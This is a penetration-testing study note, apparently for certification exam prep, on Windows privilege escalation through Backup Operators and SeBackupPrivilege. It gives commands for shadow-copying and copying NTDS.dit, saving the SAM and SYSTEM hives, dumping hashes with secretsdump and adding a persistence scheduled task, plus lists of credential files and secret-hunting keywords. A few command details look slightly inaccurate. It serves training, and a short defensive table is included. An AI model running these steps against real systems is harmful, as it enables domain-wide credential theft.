```markdown
---
tags:
  - cpts
  - penetration-testing
  - windows-built-in-groups
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# Windows Built-in Groups Privilege Escalation

> **🎯 Objective:** Understand and exploit the Backup Operators group to escalate privileges on a Windows system.

---

## 📋 Overview

Windows built-in groups provide specific privileges to enforce least privilege principles without granting full administrative access. These groups exist from Windows Server 2008 R2 onwards, with some exceptions. Understanding membership implications is crucial for both privilege escalation and security assessment.

**Key Concepts:**
- Backup Operators
- SeBackupPrivilege
- NTDS.dit extraction

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
whoami /groups
```

### Service-Specific Enumeration
```bash
whoami /priv
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Backup Operators membership | High | Critical |
| SeBackupPrivilege enabled | Medium | High |
| NTDS.dit accessible via shadow copy | High | Critical |

### Misconfiguration Checklist
- [ ] Backup Operators group membership without justification
- [ ] SeBackupPrivilege available but not used for legitimate purposes
- [ ] Lack of monitoring for privilege usage and file access

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Backup Operators Privilege Escalation
```bash
# Check current group memberships
whoami /groups

# Look for:
BUILTIN\Backup Operators                       Group S-1-5-32-551

# Enable SeBackupPrivilege
Import-Module .\SeBackupPrivilegeUtils.dll
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

### Attack Vector 2: NTDS.dit Extraction
```bash
diskshadow.exe
DISKSHADOW> set verbose on
DISKSHADOW> set metadata C:\Windows\Temp\meta.cab
DISKSHADOW> set context clientaccessible
DISKSHADOW> set context persistent
DISKSHADOW> begin backup
DISKSHADOW> add volume C: alias cdrive
DISKSHADOW> create
DISKSHADOW> expose %cdrive% E:
DISKSHADOW> end backup
DISKSHADOW> exit

# Copy NTDS.dit from shadow copy use robocopy builtin util
Copy-FileSeBackupPrivilege E:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

### Attack Vector 3: Registry Hive Extraction
```bash
reg save HKLM\SYSTEM SYSTEM.SAV
reg save HKLM\SAM SAM.SAV
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Extract credentials from NTDS.dit
secretsdump.py -ntds ntds.dit -system SYSTEM -hashes lmhash:nthash LOCAL
```

### Persistence & Lateral Movement
```bash
# Create a scheduled task for persistence
schtasks /create /tn "BackupTask" /tr "powershell.exe -c 'Copy-FileSeBackupPrivilege E:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit'"
```

---

## 🗺️ Exam Mental Model

```text
Windows Built-in Groups -> Backup Operators -> SeBackupPrivilege -> NTDS.dit Extraction
```

> [!SUCCESS] Rule of Thumb for Windows Privilege Escalation
> Always check group memberships and privilege status before attempting to escalate.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Backup Operators membership abuse | Monitor `whoami /groups` output | Regular audits, remove unnecessary accounts |
| SeBackupPrivilege usage | Audit event logs for privilege use | Implement monitoring and alerting |
| NTDS.dit access attempts | Monitor file system changes | Use EDR solutions to detect unusual activities |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Backup Operators membership provides extensive file system access.
> 2. SeBackupPrivilege can bypass most ACL restrictions.
> 3. NTDS.dit extraction is possible via shadow copy technique.
> 4. Regular audits and monitoring are essential for detection.

---

## 🔗 Related Topics

- [[Windows Privileges]]
- [[NTDS.dit Extraction]]
- [[Shadow Copy]]

---

## 🧪 Practice

- [ ] HTB Room: Windows Built-in Groups
- [ ] CTF Challenge: Backup Operators Exploitation
- [ ] Reproduce exploit manually without tools
```